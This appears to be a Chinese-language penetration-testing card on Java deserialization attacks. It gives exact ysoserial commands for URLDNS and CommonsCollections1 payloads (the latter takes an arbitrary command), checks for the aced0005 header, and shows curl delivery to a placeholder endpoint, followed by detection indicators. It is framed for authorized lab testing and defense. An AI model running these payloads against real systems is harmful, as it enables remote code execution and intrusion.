# Java 反序列化与 ysoserial 检查（R-WEB-39）

- 服务：Java 原生反序列化入口与 ysoserial 载荷构造 ｜ 端口：HTTP/HTTPS 目标端口 ｜ 动作：列出 ysoserial 链及依赖、生成 URLDNS 与 CommonsCollections1 测试载荷、核对序列化流头并用 curl 验证传输；记录目标依赖与版本匹配条件 ｜ 工具：ysoserial v0.0.6、OpenJDK 25.0.5、curl、xxd、base64 ｜ 适用系统与版本：Kali GNU/Linux Rolling（WSL2），OpenJDK 25.0.5；ysoserial v0.0.6 在本地隔离靶场实测；Java 8 等旧版本可省略 `--add-opens` 模块开放参数 ｜ 前提：仅在自有或已明确授权的测试应用和本地隔离靶场验证；使用测试回调地址与良性命令，不向生产系统投递命令执行载荷；目标必须实际调用 Java 反序列化且 classpath 存在匹配依赖 ｜ 占位符：`<YSOSERIAL_JAR>`、`<CALLBACK_URL>`、`<PAYLOAD_CLASS>`、`<COMMAND>`、`<PAYLOAD_FILE>`、`<UPLOAD_ENDPOINT>` ｜ 证据状态：靶场实测

## ysoserial 链与载荷生成

`java --add-opens java.base/java.util=ALL-UNNAMED --add-opens java.base/java.net=ALL-UNNAMED --add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/sun.reflect.annotation=ALL-UNNAMED -jar <YSOSERIAL_JAR> | head -n 30`
条件：需要列出 ysoserial 可用载荷、作者和依赖说明时使用；OpenJDK 25 需要开放 `java.base` 模块，Java 8 可去掉 `--add-opens` 参数。
作用：本机输出 `CommonsBeanutils1`、`CommonsCollections1`、`URLDNS` 等载荷及版本依赖；列表只表示工具能生成载荷，不表示目标存在对应依赖或可利用。
`java --add-opens java.base/java.util=ALL-UNNAMED --add-opens java.base/java.net=ALL-UNNAMED --add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/sun.reflect.annotation=ALL-UNNAMED -jar <YSOSERIAL_JAR> URLDNS <CALLBACK_URL> > <PAYLOAD_FILE>`
条件：需要使用 URLDNS 在授权测试中验证目标是否解析测试域名时使用；`<CALLBACK_URL>` 必须是自有或获授权的回调地址，不指向真实业务主机。
作用：本机生成 281 字节载荷，无 stderr 输出；它只包含 URL 对象图，用于观察目标反序列化时是否发起 DNS 解析，不执行命令。
`wc -c <PAYLOAD_FILE> && xxd -p -l 8 <PAYLOAD_FILE>`
条件：需要确认生成的载荷大小和 Java 序列化流头，排查空文件或编码污染时使用。
作用：本地 URLDNS 载荷输出字节数 `281`，十六进制前缀为 `aced000573720011`；Java 序列化流以 `aced0005` 开始，可作为区分文本/Base64/其他协议格式的线索。
`base64 -w0 <PAYLOAD_FILE> | head -c 80`
条件：需要将二进制载荷放入 JSON、Cookie 或仅接受文本的测试参数时使用；应确认目标确实先 Base64 解码再反序列化。
作用：本地输出以 `rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9s...` 开头；Base64 编码只改变传输表示，不改变服务端是否反序列化。
`java --add-opens java.base/java.util=ALL-UNNAMED --add-opens java.base/java.net=ALL-UNNAMED --add-opens java.base/java.lang=ALL-UNNAMED --add-opens java.base/sun.reflect.annotation=ALL-UNNAMED -jar <YSOSERIAL_JAR> <PAYLOAD_CLASS> '<COMMAND>' > <PAYLOAD_FILE>`
条件：目标已确认调用反序列化，且通过依赖核对怀疑 classpath 存在 `<PAYLOAD_CLASS>` 所需库时使用；`<PAYLOAD_CLASS>` 如 `CommonsCollections1`，`<COMMAND>` 使用本地无害测试命令。
作用：本机用 `CommonsCollections1` 生成 1394 字节载荷，十六进制前缀为 `aced000573720032`，stderr 为空；CommonsCollections1 依赖目标具备 `commons-collections:3.1` 等匹配类，仅生成成功不能证明目标触发。
`xxd -p -l 8 <PAYLOAD_FILE>`
条件：需要在更换 `<PAYLOAD_CLASS>` 后复核载荷流头，并排除重定向把错误文本写入文件时使用。
作用：输出前 8 字节十六进制；若为空、以 `ERROR` 开头或不是 `aced0005`，应先检查参数顺序、Java 版本、依赖和 stdout/stderr 重定向。

## 提交与传输验证

`curl -sS -o /dev/null -w '%{http_code} %{size_upload}\n' --data-binary @<PAYLOAD_FILE> -H 'Content-Type: application/x-java-serialized-object' <UPLOAD_ENDPOINT>`
条件：需要在本地隔离模拟端点验证载荷可上传、或向获授权的测试接口提交测试数据时使用；`<UPLOAD_ENDPOINT>` 为完整目标 URL。
作用：本机对模拟端点提交 URLDNS 载荷返回 `200 281`，提交 CommonsCollections1 载荷返回 `200 1394`；这只证明请求传输和模拟端点接收，不等于真实目标执行了反序列化或命令。
`curl -sS -D - -o /dev/null --data-binary @<PAYLOAD_FILE> -H 'Content-Type: application/x-java-serialized-object' <UPLOAD_ENDPOINT> | head -n 12`
条件：需要观察服务端是否改写状态、返回序列化错误页或被 WAF 拦截时使用；仅在授权测试环境执行。
作用：输出响应状态与关键头；若出现 403/415/500、WAF 页面或应用异常堆栈，应保留原始响应并与正常请求对照，避免只凭状态码判断漏洞。

## 预期输出与失败分支

- 本地实测覆盖 ysoserial v0.0.6 在 OpenJDK 25.0.5 下加载 `--add-opens` 参数、列出载荷、生成 URLDNS 281 字节与 CommonsCollections1 1394 字节、`aced0005` 流头、Base64 前缀及 curl 上传状态；目标端反序列化/命令执行未在本地模拟服务中验证，只验证传输。
- 常见失败包括未加 `--add-opens` 导致 `InaccessibleObjectException`、Java 8 不识别 `--add-opens`、`<PAYLOAD_CLASS>` 拼写或参数错误、目标 classpath 缺少 commons-collections 等依赖、目标没有调用 `ObjectInputStream`、输入被 Base64/JSON 包装、WAF 拦截二进制 `aced0005`、服务端超时或返回通用错误页。
- URLDNS 依赖目标解析域名，测试前应准备授权回调监听器并确认 DNS 查询来源；没有回调可能是网络不出站、解析器缓存、目标未反序列化或入口过滤，不能直接下结论。
- 命令执行载荷必须在授权隔离环境用可验证的无害标记测试；不要把“载荷生成成功”“HTTP 200”“DNS 回调”混同为 `Runtime.exec` 成功，且禁止对生产系统提交命令执行载荷。

## 对应检测观测

- Web/WAF 日志中的二进制 POST 请求体、`Content-Type: application/x-java-serialized-object`、以 `aced0005` 开头或 Base64 `rO0AB` 开头的长参数，异常序列化数据上传、接口 415/500 与重复上传可作为线索。
- 应用日志中的 `ObjectInputStream`、`InvalidClassException`、`ClassNotFoundException`、`StreamCorruptedException`、反序列化过滤拒绝（`ObjectInputFilter`）或堆栈异常；WAF 对序列化魔术字节和类名字符串的规则命中应结合原始报文。
- 主机/网络侧观测到目标 Java 进程异常 DNS 解析、出站连接、子进程创建或临时文件写入；若使用回调服务器验证，应记录回调时间、来源 IP 和授权范围。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地隔离靶场使用 OpenJDK 25.0.5、ysoserial v0.0.6 与模拟 HTTP 端点实测载荷列表、生成、流头、Base64 和上传状态。
- ysoserial 按上游许可发布，OpenJDK 按 GPLv2 with Classpath Exception 发布；载荷依赖和类版本以目标实际 classpath 及工具版本为准。
- 卡片不包含真实目标、真实回调域名或生产命令执行载荷。
